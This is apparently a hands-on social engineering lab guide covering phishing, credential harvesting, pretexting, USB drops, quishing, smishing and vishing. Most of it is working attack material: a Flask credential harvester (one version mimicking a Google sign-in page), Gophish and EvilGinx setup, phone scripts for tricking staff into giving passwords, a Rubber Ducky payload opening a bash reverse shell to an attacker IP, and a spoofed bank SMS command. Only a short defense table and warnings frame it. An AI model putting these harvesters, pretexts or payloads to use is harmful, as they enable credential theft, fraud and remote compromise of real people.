# Social Engineering & Phishing — Lab

## Overview

Humans are the weakest link. Social engineering bypasses firewalls, encryption, and everything else by targeting the person at the keyboard. This lab covers phishing campaigns, credential harvesting, pretexting, and USB drops — all against **your own accounts and devices**.

**WARNING: Never deploy against real people. Phishing is a crime.**

---

## 1. The Social Engineering Toolkit (SET)

### Install

```bash
sudo apt install -y set
sudo setoolkit
```

### Phishing Attack Vector

1. Select: `Social-Engineering Attacks → Website Attack Vectors → Credential Harvester Attack Method → Site Cloner`
2. Enter your IP: `YOUR_LAPTOP_IP`
3. Enter the URL to clone: `http://example.com` (or any login page)

SET spins up a cloned site on port 80. When the target enters credentials, SET captures them.

### Manual with Python

```python
#!/usr/bin/env python3
# phishing_server.py — Run on your laptop
from flask import Flask, request
import datetime

app = Flask(__name__)

@app.route("/", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        username = request.form.get("username", "")
        password = request.form.get("password", "")
        print(f"[+] CAPTURED: {username}:{password}")
        with open("captured_creds.txt", "a") as f:
            f.write(f"[{datetime.datetime.now()}] {username}:{password}\n")
        return "<script>window.location='https://real-site.com';</script>"
    
    # Serve a cloned login page
    return """
    <!DOCTYPE html>
    <html><head><title>Login</title></head><body>
    <form method="POST">
        <input type="text" name="username" placeholder="Username"><br>
        <input type="password" name="password" placeholder="Password"><br>
        <input type="submit" value="Login">
    </form>
    </body></html>
    """

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80, debug=False)
```

---

## 2. EvilGinx — Phishing with Real-Time Proxy

EvilGinx proxies the real site in real-time. The target sees the real page, enters credentials, and EvilGinx captures them while forwarding to the real server (so login actually succeeds — target never suspects).

### Install

```bash
git clone https://github.com/kgretzky/evilginx2.git
cd evilginx2
go build
```

### Configure

```bash
sudo ./evilginx -p 443 -t 80 -d yourdomain.com
```

Then set up a phishing domain and configure which site to proxy.

---

## 3. Gophish — Full Phishing Campaign Framework

### Install

```bash
wget https://github.com/gophish/gophish/releases/latest/download/gophish-v0.12.1-linux-64bit.zip
unzip gophish*.zip
cd gophish
sudo chmod +x gophish
```

### Edit config

```bash
# Edit config.json to set admin server and phishing server
# Default: admin https://0.0.0.0:3333, phishing http://0.0.0.0:80
```

### Run

```bash
sudo ./gophish
```

Access admin panel at `https://YOUR_IP:3333` (default creds: admin/gophish).

### Campaign workflow

1. **Users & Groups** — Add target email addresses
2. **Email Templates** — Create phishing email with HTML
3. **Landing Pages** — Clone a login page, capture credentials
4. **Sending Profiles** — Configure SMTP (use a throwaway SMTP server)
5. **Campaigns** — Launch, monitor, export results

Gophish tracks:
- Who opened the email
- Who clicked the link
- Who entered credentials
- Who downloaded attachments

---

## 4. Pretexting — The Script

Pretexting is creating a believable scenario. Examples:

### IT Support call

```
"Hi [Name], this is [Fake Name] from IT support. We're rolling out
a critical security update tonight and need to verify your credentials
to make sure your account isn't locked out. Can you confirm your
username and current password?"
```

### Third-party vendor

```
"Hi, I'm [Name] from [Real Vendor]. We're doing a security audit
of your company's network per your CISO's request. I need to verify
a few things about your firewall configuration. Do you have
5 minutes?"
```

### Urgent/Authority pretexts

- "Your CEO asked me to reach out urgently..."
- "This is [Name] from HR. There's been a breach..."
- "This is [Name] from compliance. We need to verify immediately..."

---

## 5. USB Drop Attack

### Create a "lost" USB with a payload

```bash
# Format USB
sudo mkfs.vfat /dev/sdb1

# Create an autorun or disguise as a document
# The USB appears to contain an interesting file
echo "Salary_Review_2026_Q2.pdf" > /media/usb/Salary_Review_2026_Q2.pdf.url

# Hide a reverse shell in a legitimate-looking file
# Using a HID attack (Rubber Ducky style)
# Or a simple Python script disguised as a PDF
cp /bin/bash /media/usb/payload
chmod +x /media/usb/payload
```

### Rubber Ducky / BadUSB (HID Attack)

```bash
# Ducky Script — Keystroke injection
REM Payload: Open terminal, download and execute reverse shell
DELAY 1000
GUI r
DELAY 500
STRING terminal
ENTER
DELAY 1000
STRING bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"
ENTER
```

---

## 6. QR Code Phishing (Quishing)

```bash
# Generate a QR code pointing to your phishing site
sudo apt install -y qrencode
qrencode -o phishing_qr.png "http://YOUR_IP/login"
```

Print it out, stick it on a wall near the target. Anyone scanning it visits your phishing site.

---

## 7. SMS Phishing (Smishing)

```bash
# Using email-to-SMS gateways (see sms-spoofing-lab.md)
swaks --to "5551234567@tmomail.net" \
      --from "security@bank.com" \
      --header "Subject: " \
      --body "ALERT: Unusual login detected. Verify now: http://YOUR_IP/login"
```

---

## 8. Caller ID Spoofing (Vishing)

### Using Asterisk (PBX)

```bash
sudo apt install -y asterisk

# Configure SIP trunk and set caller ID
# In /etc/asterisk/sip.conf:
# [spoof]
# type=peer
# host=dynamic
# callerid="Bank Security" <8005550199>
```

Free services: SpoofCard, SpoofTel (use only on yourself).

---

## 9. Full Phishing Lab Script

```bash
#!/bin/bash
# Social engineering lab — test on yourself

LAPTOP_IP=$(ip addr show | grep "inet " | grep -v 127.0.0.1 | awk '{print $2}' | cut -d/ -f1 | head -1)

echo "========================================="
echo "Social Engineering Lab"
echo "Laptop IP: $LAPTOP_IP"
echo "========================================="

# 1. Start a credential harvester
echo ""
echo "[1] Starting credential harvester on port 80..."
cat > /tmp/phish_server.py << 'PYEOF'
from flask import Flask, request
import datetime

app = Flask(__name__)

@app.route("/", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        u = request.form.get("username", "")
        p = request.form.get("password", "")
        print(f"[+] CAPTURED: {u}:{p}")
        with open("/tmp/creds.txt", "a") as f:
            f.write(f"[{datetime.datetime.now()}] {u}:{p}\n")
        return "<script>window.location='https://www.google.com'</script>"
    
    return """<html><head><title>Google Account</title></head><body style="font-family:sans-serif;text-align:center;padding:50px">
    <h2>Sign in with Google</h2><form method="POST">
    <input type="email" name="username" placeholder="Email" style="width:300px;padding:10px" required><br><br>
    <input type="password" name="password" placeholder="Password" style="width:300px;padding:10px" required><br><br>
    <button type="submit" style="padding:10px 30px">Sign In</button></form></body></html>"""

app.run(host="0.0.0.0", port=80, debug=False)
PYEOF

sudo python3 /tmp/phish_server.py &
echo "[+] Phishing page: http://$LAPTOP_IP"

# 2. Start a listener for reverse shell
echo ""
echo "[2] Starting reverse shell listener on port 4444..."
nc -lvnp 4444 &
echo "[+] Listener: nc $LAPTOP_IP 4444"

# 3. Generate QR code
echo ""
echo "[3] Generating QR code for phishing page..."
qrencode -o /tmp/phish_qr.png "http://$LAPTOP_IP" 2>/dev/null || echo "  Install qrencode: sudo apt install qrencode"
echo "[+] QR code saved: /tmp/phish_qr.png"

echo ""
echo "========================================="
echo "Lab active. Send yourself to:"
echo "  - http://$LAPTOP_IP (phishing page)"
echo "  - nc $LAPTOP_IP 4444 (reverse shell)"
echo "  - QR code in /tmp/phish_qr.png"
echo ""
echo "Press Enter to stop."
read

kill %1 %2 2>/dev/null
sudo pkill -f phish_server.py
echo "[+] Lab stopped."
```

---

## 10. Defense Against Social Engineering

| Attack | Defense |
|---|---|
| Phishing emails | DMARC, SPF, DKIM; user training; email filtering |
| Credential harvesting | 2FA/MFA — password alone becomes useless |
| Pretexting calls | Verify identity: call back on official number |
| USB drops | Disable autorun, don't plug unknown USB drives |
| QR code phishing | Verify URL before visiting; use QR scanner that shows URL |
| SMS phishing (smishing) | Never click links in SMS; verify with official channels |
| Vishing (phone calls) | Never give passwords over phone; call back official number |

---

## Security Notes

- **All labs on yourself only** — social engineering against real people is illegal and harmful
- Phishing is the #1 initial access vector in real breaches (80%+ of attacks start with a phishing email)
- After this lab: try to phish yourself. If you'd fall for your own attack, improve your opsec
- Gophish is a legitimate pentesting tool — use it to test your own organization with written authorization
